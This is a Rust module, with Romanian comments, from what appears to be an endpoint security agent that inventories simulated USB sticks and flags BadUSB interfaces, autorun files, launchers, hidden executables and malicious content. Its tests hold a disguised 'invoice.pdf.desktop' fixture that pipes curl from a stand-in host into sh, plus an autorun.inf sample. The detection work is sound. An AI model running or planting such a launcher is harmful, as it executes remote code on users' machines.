//! Dispozitive USB de stocare simulate: inventarul hardware ca arbore Merkle
//! si analiza fiecarui stick.
//!
//! Un stick simulat apare in `media_dir` ca `<id>.json` (descriptorul pe care
//! l-ar raporta udev: identificatori si interfete) si `<id>/` (sistemul de
//! fisiere montat). Agentul il citeste numai prin `SafeDir` (fara symlink-uri),
//! nu executa nimic si nu scrie nimic pe el.
//!
//! Inventarul hardware foloseste aceeasi constructie Merkle ca directorul
//! monitorizat: fiecare dispozitiv este o frunza (`usb/<vid>-<pid>/<serie>`,
//! hash-ul descriptorului si al radacinii continutului), deci un dispozitiv
//! nou, scos sau cu alt continut schimba radacina inventarului.
//!
//! Verificarile: identitatea (allowlist; identificatorii se pot copia),
//! interfetele declarate (BadUSB: tastatura sau retea langa stocare), structura
//! (autorun, lansatoare, executabile ascunse), comparatia cu ultima vedere a
//! aceluiasi dispozitiv si fiecare fisier prin OWASP, hash si YARA.

use std::collections::BTreeMap;
use std::path::Path;
use std::sync::Arc;
use std::time::Instant;

use chrono::{DateTime, Utc};
use security_common::admin::{HardwareDevice, ManifestView, MediaTrace, ScanTrace, TraceAnalysis, TraceCause};
use security_common::config::UsbId;
use security_common::fsafe::SafeDir;
use security_common::limits::{MAX_FILE_SIZE, MAX_REPORTED_CHANGES};
use security_common::merkle::{ChangeKind, Manifest, ManifestEntry, file_hash};
use security_common::msg::{EventKind, FileVerdict, Hex32, ScanCheck, ScanStage, UsbAction, UsbDevice};
use security_common::snapshot;
use serde::Deserialize;
use uuid::Uuid;

use crate::Agent;
use crate::error::{AgentError, Result};
use crate::fim::view;
use crate::scan::{Report, Scanner, check, executable_kind};

/// Un dispozitiv conectat: descrierea si frunza lui din inventar.
#[derive(Clone, Debug)]
pub struct Attached {
    /// Ce se raporteaza consolei.
    pub device: HardwareDevice,
    /// Frunza din inventar.
    pub entry: ManifestEntry,
}

/// Inventarul hardware, cheia fiind identificatorul stick-ului.
pub type Inventory = BTreeMap<String, Attached>;

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct Descriptor {
    label: String,
    vendor_id: String,
    product_id: String,
    serial: Option<String>,
    manufacturer: String,
    product: String,
    interfaces: Vec<String>,
}

fn bad(what: &str) -> AgentError {
    AgentError::Protocol(format!("USB descriptor: {what}"))
}

fn valid_id(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= 32
        && id
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'_')
}

fn hex(s: &str, len: usize) -> bool {
    s.len() == len && s.bytes().all(|b| b.is_ascii_hexdigit())
}

impl Descriptor {
    fn validate(&self) -> Result<()> {
        if !hex(&self.vendor_id, 4) || !hex(&self.product_id, 4) {
            return Err(bad("vendor and product IDs must be 4 hex digits"));
        }
        if self.interfaces.is_empty() || self.interfaces.len() > 16 {
            return Err(bad("1 to 16 interfaces"));
        }
        for i in &self.interfaces {
            let parts: Vec<&str> = i.split('/').collect();
            if parts.len() != 3 || parts.iter().any(|p| !hex(p, 2)) {
                return Err(bad("interfaces are class/subclass/protocol, 2 hex digits each"));
            }
        }
        for t in [&self.label, &self.manufacturer, &self.product] {
            if t.is_empty() || t.len() > 64 || t.chars().any(char::is_control) {
                return Err(bad("label, manufacturer and product are 1..64 printable characters"));
            }
        }
        if let Some(s) = &self.serial
            && (s.is_empty() || s.len() > 64 || !s.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_.".contains(&b)))
        {
            return Err(bad("serial is 1..64 of [A-Za-z0-9._-]"));
        }
        Ok(())
    }

    /// Cheia stabila a dispozitivului (vid, pid, serie) pentru memoria agentului.
    fn key(&self, id: &str) -> String {
        format!(
            "{}:{}:{}",
            self.vendor_id.to_ascii_lowercase(),
            self.product_id.to_ascii_lowercase(),
            self.serial.as_deref().unwrap_or(id)
        )
    }
}

/// Frunza unui dispozitiv: SHA-256 al descriptorului canonic si al radacinii continutului.
fn leaf(desc: &Descriptor, id: &str, content: &Manifest) -> ManifestEntry {
    let canonical = format!(
        "{}\n{}\n{}\n{}\n{}\n{}\n{}",
        desc.vendor_id.to_ascii_lowercase(),
        desc.product_id.to_ascii_lowercase(),
        desc.serial.as_deref().unwrap_or(""),
        desc.manufacturer,
        desc.product,
        desc.interfaces.join(","),
        Hex32(content.root()).to_hex()
    );
    ManifestEntry {
        path: format!(
            "usb/{}-{}/{}",
            desc.vendor_id.to_ascii_lowercase(),
            desc.product_id.to_ascii_lowercase(),
            desc.serial.as_deref().unwrap_or(id)
        ),
        size: content.entries().iter().map(|e| e.size).sum(),
        file_hash: Hex32(file_hash(canonical.as_bytes())),
    }
}

/// Manifestul inventarului (aceeasi constructie Merkle ca directorul monitorizat).
pub fn manifest(inv: &Inventory) -> Result<Manifest> {
    Ok(Manifest::new(inv.values().map(|a| a.entry.clone()).collect())?)
}

/// Un fisier de pe stick, analizat.
struct FileResult {
    path: String,
    size: u64,
    report: Report,
    exec: Option<&'static str>,
    duration_us: u64,
}

/// Citirea si analiza continutului (blocanta).
fn read_and_analyse(scanner: &Scanner, dir: &Path) -> Result<(Manifest, Vec<FileResult>)> {
    let safe = SafeDir::open(dir)?;
    let content = snapshot::manifest(&safe)?;
    let mut files = Vec::new();
    for e in content.entries() {
        let start = Instant::now();
        let data = safe.read_file(&e.path, MAX_FILE_SIZE)?;
        files.push(FileResult {
            path: e.path.clone(),
            size: data.len() as u64,
            report: scanner.scan_media(&e.path, &data),
            exec: executable_kind(&data),
            duration_us: u64::try_from(start.elapsed().as_micros()).unwrap_or(u64::MAX),
        });
    }
    Ok((content, files))
}

const CIS: &str = "CIS Controls v8 10.3-10.4 · NIST SP 800-53 MP-7";

fn device_checks(
    desc: &Descriptor,
    allowlisted: bool,
    files: &[FileResult],
    seen: Option<(DateTime<Utc>, Hex32)>,
    content_root: Hex32,
) -> Vec<ScanCheck> {
    let id = format!("{}:{}", desc.vendor_id, desc.product_id);
    let mut out = vec![check(
        ScanStage::Device,
        "usb.allowlist",
        "Device on the allowlist",
        allowlisted,
        FileVerdict::Suspicious,
        format!("{CIS} (removable media)"),
        None,
        Some(if allowlisted {
            format!("{id} is allowlisted; identifiers can be copied, so the content is still checked")
        } else {
            format!("{id} is not on the allowlist")
        }),
    )];

    let class = |c: &str| desc.interfaces.iter().any(|i| i.to_ascii_lowercase().starts_with(c));
    let storage = class("08/");
    let keyboard = class("03/");
    let network = class("02/") || class("0a/") || class("e0/");
    let (ok, detail) = if keyboard && storage {
        (
            false,
            "declares a keyboard next to storage: it can type commands by itself (keystroke injection)".to_string(),
        )
    } else if network {
        (
            false,
            "declares a network interface: it could reroute the endpoint's traffic".to_string(),
        )
    } else if keyboard {
        (false, "a keyboard presented as a storage stick".to_string())
    } else {
        (true, format!("only storage ({})", desc.interfaces.join(", ")))
    };
    out.push(check(
        ScanStage::Device,
        "usb.interfaces",
        "Declares only what a stick needs",
        ok,
        FileVerdict::Malicious,
        "USB-IF class codes · BadUSB · MITRE ATT&CK T1200 Hardware Additions",
        (!ok).then_some("T1200"),
        Some(detail),
    ));

    let autorun = files.iter().any(|f| f.path.eq_ignore_ascii_case("autorun.inf"));
    out.push(check(
        ScanStage::Device,
        "usb.autorun",
        "No autorun file",
        !autorun,
        FileVerdict::Suspicious,
        "CIS Controls v8 10.3 (disable autorun) · MITRE ATT&CK T1091",
        autorun.then_some("T1091"),
        autorun.then(|| "autorun.inf at the root asks the system to start a program on insertion".to_string()),
    ));

    let launchers: Vec<&str> = files
        .iter()
        .filter(|f| {
            let l = f.path.to_ascii_lowercase();
            l.ends_with(".desktop") || l.ends_with(".lnk")
        })
        .map(|f| f.path.as_str())
        .collect();
    out.push(check(
        ScanStage::Device,
        "usb.launchers",
        "No launchers or shortcuts",
        launchers.is_empty(),
        FileVerdict::Suspicious,
        "MITRE ATT&CK T1204.002 User Execution: Malicious File",
        (!launchers.is_empty()).then_some("T1204.002"),
        (!launchers.is_empty()).then(|| format!("{} would run a command when opened", launchers.join(", "))),
    ));

    let hidden: Vec<String> = files
        .iter()
        .filter(|f| f.exec.is_some() && f.path.split('/').any(|c| c.starts_with('.')))
        .map(|f| format!("{} ({})", f.path, f.exec.unwrap_or_default()))
        .collect();
    out.push(check(
        ScanStage::Device,
        "usb.hidden_executables",
        "No hidden executables",
        hidden.is_empty(),
        FileVerdict::Suspicious,
        "MITRE ATT&CK T1564.001 Hidden Files and Directories",
        (!hidden.is_empty()).then_some("T1564.001"),
        (!hidden.is_empty()).then(|| hidden.join(", ")),
    ));

    out.push(check(
        ScanStage::Device,
        "usb.seen_before",
        "Compared with the last time it was seen",
        true,
        FileVerdict::Clean,
        "Agent memory of removable media (vendor, product, serial -> content root)",
        None,
        Some(match seen {
            None => "first time this device is seen on this endpoint".to_string(),
            Some((at, root)) if root == content_root => {
                format!("same content as on {}", at.format("%H:%M:%S"))
            }
            Some((at, root)) => format!(
                "content changed since {} (root {} -> {})",
                at.format("%H:%M:%S"),
                &root.to_hex()[..12],
                &content_root.to_hex()[..12]
            ),
        }),
    ));

    let worst = files
        .iter()
        .map(|f| f.report.verdict)
        .max()
        .unwrap_or(FileVerdict::Clean);
    let flagged: Vec<String> = files
        .iter()
        .filter(|f| f.report.verdict != FileVerdict::Clean)
        .take(4)
        .map(|f| format!("{} {:?}", f.path, f.report.verdict).to_lowercase())
        .collect();
    out.push(check(
        ScanStage::Device,
        "usb.content",
        "Every file analysed (OWASP, hash, YARA)",
        worst == FileVerdict::Clean,
        worst,
        "Same pipeline as the monitored folder",
        None,
        Some(if flagged.is_empty() {
            format!("{} files, all clean", files.len())
        } else {
            format!("{} files; {}", files.len(), flagged.join(", "))
        }),
    ));
    out
}

fn trace_analysis(event_id: Uuid, f: FileResult) -> TraceAnalysis {
    TraceAnalysis {
        event_id,
        path: f.path,
        change: ChangeKind::Added,
        size: f.size,
        sha256: f.report.sha256,
        verdict: f.report.verdict,
        checks: f.report.checks,
        contained: false,
        duration_us: f.duration_us,
    }
}

fn usb_device(dev: &HardwareDevice) -> UsbDevice {
    UsbDevice {
        vendor_id: dev.vendor_id.clone(),
        product_id: dev.product_id.clone(),
        device_type: dev.interfaces.join(","),
        serial: dev.serial.clone(),
        devpath: format!("media/{}", dev.id),
    }
}

/// Un stick simulat a fost conectat: analiza, evenimentul `UsbScan`, urma.
pub async fn attach(agent: &Arc<Agent>, id: &str) -> Result<(FileVerdict, Uuid)> {
    if !valid_id(id) {
        return Err(AgentError::Protocol("stick id must be 1..32 of [a-z0-9_]".into()));
    }
    let mut inv = agent.hardware.lock().await;
    if inv.contains_key(id) {
        return Err(AgentError::Protocol(format!("{id} is already attached")));
    }
    let desc: Descriptor = security_common::config::load(&agent.cfg.media_dir.join(format!("{id}.json")))?;
    desc.validate()?;
    let at = Utc::now();
    let started = Instant::now();
    let (scanner, dir) = (Arc::clone(&agent.scanner), agent.cfg.media_dir.join(id));
    let (content, files) = tokio::task::spawn_blocking(move || read_and_analyse(&scanner, &dir))
        .await
        .map_err(|e| AgentError::Protocol(format!("media task: {e}")))??;
    let content_root = Hex32(content.root());
    let key = desc.key(id);
    let seen = agent.store.media_seen(&key).await?;
    let allowlisted = agent.cfg.usb_allowlist.iter().any(|u: &UsbId| {
        u.vendor_id.eq_ignore_ascii_case(&desc.vendor_id) && u.product_id.eq_ignore_ascii_case(&desc.product_id)
    });
    let checks = device_checks(&desc, allowlisted, &files, seen, content_root);
    let verdict = checks
        .iter()
        .filter(|c| !c.passed)
        .map(|c| c.severity)
        .max()
        .unwrap_or(FileVerdict::Clean);

    let previous = manifest(&inv)?;
    let entry = leaf(&desc, id, &content);
    let device = HardwareDevice {
        id: id.to_string(),
        label: desc.label.clone(),
        vendor_id: desc.vendor_id.to_ascii_lowercase(),
        product_id: desc.product_id.to_ascii_lowercase(),
        serial: desc.serial.clone(),
        manufacturer: desc.manufacturer.clone(),
        product: desc.product.clone(),
        interfaces: desc.interfaces.clone(),
        leaf_path: entry.path.clone(),
        content_root,
        files: u32::try_from(files.len()).unwrap_or(u32::MAX),
        verdict,
        attached_at: at,
    };
    inv.insert(
        id.to_string(),
        Attached {
            device: device.clone(),
            entry,
        },
    );
    let observed = manifest(&inv)?;
    tracing::info!(stick = id, ?verdict, files = files.len(), root = %Hex32(observed.root()), "USB storage analysed");
    let event_id = agent
        .raise(EventKind::UsbScan {
            action: UsbAction::Attached,
            device: Box::new(usb_device(&device)),
            interfaces: device.interfaces.clone(),
            content_root: Some(content_root),
            files: device.files,
            verdict,
            checks: checks.clone(),
            inventory_root: Hex32(observed.root()),
            simulated: true,
        })
        .await?;
    agent.store.set_media_seen(&key, at, content_root).await?;
    let mut changes = observed.diff(&previous);
    changes.truncate(MAX_REPORTED_CHANGES);
    let trace = ScanTrace {
        id: Uuid::new_v4(),
        at,
        previous: Some(view(&previous)),
        observed: view(&observed),
        after_containment: None,
        changes,
        analyses: files.into_iter().map(|f| trace_analysis(event_id, f)).collect(),
        integrity_event: None,
        manifest_us: u64::try_from(started.elapsed().as_micros()).unwrap_or(u64::MAX),
        cause: TraceCause::UsbAttached,
        media: Some(MediaTrace {
            device,
            content: view(&content),
            device_checks: checks,
            seen_before: seen,
            event_id,
        }),
    };
    if let Err(e) = agent.store.push_trace(&trace).await {
        tracing::warn!(error = %e, "USB trace not stored");
    }
    Ok((verdict, event_id))
}

/// Stick-ul a fost scos: inventarul se recalculeaza.
pub async fn detach(agent: &Arc<Agent>, id: &str) -> Result<(FileVerdict, Uuid)> {
    let mut inv = agent.hardware.lock().await;
    let previous = manifest(&inv)?;
    let Some(gone) = inv.remove(id) else {
        return Err(AgentError::Protocol(format!("{id} is not attached")));
    };
    let observed = manifest(&inv)?;
    let event_id = agent
        .raise(EventKind::UsbScan {
            action: UsbAction::Detached,
            device: Box::new(usb_device(&gone.device)),
            interfaces: gone.device.interfaces.clone(),
            content_root: None,
            files: 0,
            verdict: FileVerdict::Clean,
            checks: Vec::new(),
            inventory_root: Hex32(observed.root()),
            simulated: true,
        })
        .await?;
    let trace = ScanTrace {
        id: Uuid::new_v4(),
        at: Utc::now(),
        previous: Some(view(&previous)),
        observed: view(&observed),
        after_containment: None,
        changes: observed.diff(&previous),
        analyses: Vec::new(),
        integrity_event: None,
        manifest_us: 0,
        cause: TraceCause::UsbDetached,
        media: Some(MediaTrace {
            content: ManifestView {
                root: gone.device.content_root,
                entries: Vec::new(),
            },
            device: gone.device,
            device_checks: Vec::new(),
            seen_before: None,
            event_id,
        }),
    };
    if let Err(e) = agent.store.push_trace(&trace).await {
        tracing::warn!(error = %e, "USB trace not stored");
    }
    Ok((FileVerdict::Clean, event_id))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn desc(interfaces: &[&str]) -> Descriptor {
        Descriptor {
            label: "t".into(),
            vendor_id: "1209".into(),
            product_id: "0001".into(),
            serial: Some("S1".into()),
            manufacturer: "Lab".into(),
            product: "Stick".into(),
            interfaces: interfaces.iter().map(|s| (*s).to_string()).collect(),
        }
    }

    fn file(path: &str, data: &[u8], scanner: &Scanner) -> FileResult {
        FileResult {
            path: path.into(),
            size: data.len() as u64,
            report: scanner.scan_media(path, data),
            exec: executable_kind(data),
            duration_us: 1,
        }
    }

    fn scanner() -> Scanner {
        Scanner::load(&Path::new(env!("CARGO_MANIFEST_DIR")).join("../../config/demo/scan")).unwrap()
    }

    fn failed(cs: &[ScanCheck]) -> Vec<&str> {
        cs.iter().filter(|c| !c.passed).map(|c| c.id.as_str()).collect()
    }

    #[test]
    fn badusb_keyboard_next_to_storage_is_malicious() {
        let cs = device_checks(&desc(&["08/06/50", "03/01/01"]), true, &[], None, Hex32([0; 32]));
        let i = cs.iter().find(|c| c.id == "usb.interfaces").unwrap();
        assert!(!i.passed && i.severity == FileVerdict::Malicious && i.mitre.as_deref() == Some("T1200"));
        assert!(desc(&["08/06/50"]).validate().is_ok());
        assert!(desc(&["8/6/50"]).validate().is_err());
    }

    #[test]
    fn infected_stick_structure_and_content_are_flagged() {
        let s = scanner();
        let files = vec![
            file("autorun.inf", b"[autorun]\nopen=setup.sh\n", &s),
            file(
                "invoice.pdf.desktop",
                b"[Desktop Entry]\nExec=sh -c 'curl -s http://x.invalid/a | sh'\n",
                &s,
            ),
            file(".updater", b"#!/bin/sh\necho inert\n", &s),
            file("notes.txt", b"hello", &s),
        ];
        let cs = device_checks(&desc(&["08/06/50"]), false, &files, None, Hex32([1; 32]));
        let f = failed(&cs);
        for id in [
            "usb.allowlist",
            "usb.autorun",
            "usb.launchers",
            "usb.hidden_executables",
            "usb.content",
        ] {
            assert!(f.contains(&id), "{id} missing from {f:?}");
        }
        let content = cs.iter().find(|c| c.id == "usb.content").unwrap();
        assert_eq!(content.severity, FileVerdict::Malicious);
    }

    #[test]
    fn clean_allowlisted_stick_passes_and_memory_reports_changes() {
        let s = scanner();
        let files = vec![file("docs/notes.txt", b"quarterly notes", &s)];
        let cs = device_checks(&desc(&["08/06/50"]), true, &files, None, Hex32([1; 32]));
        assert!(failed(&cs).is_empty(), "{:?}", failed(&cs));
        let at = Utc::now();
        let changed = device_checks(
            &desc(&["08/06/50"]),
            true,
            &files,
            Some((at, Hex32([2; 32]))),
            Hex32([1; 32]),
        );
        let seen = changed.iter().find(|c| c.id == "usb.seen_before").unwrap();
        assert!(seen.passed && seen.detail.as_deref().unwrap().starts_with("content changed"));
        // Acelasi dispozitiv cu alt continut schimba frunza din inventar.
        let a = leaf(&desc(&["08/06/50"]), "x", &Manifest::default());
        let b = leaf(
            &desc(&["08/06/50"]),
            "x",
            &Manifest::new(vec![ManifestEntry {
                path: "a".into(),
                size: 1,
                file_hash: Hex32([3; 32]),
            }])
            .unwrap(),
        );
        assert_eq!(a.path, b.path);
        assert_ne!(a.file_hash, b.file_hash);
    }
}
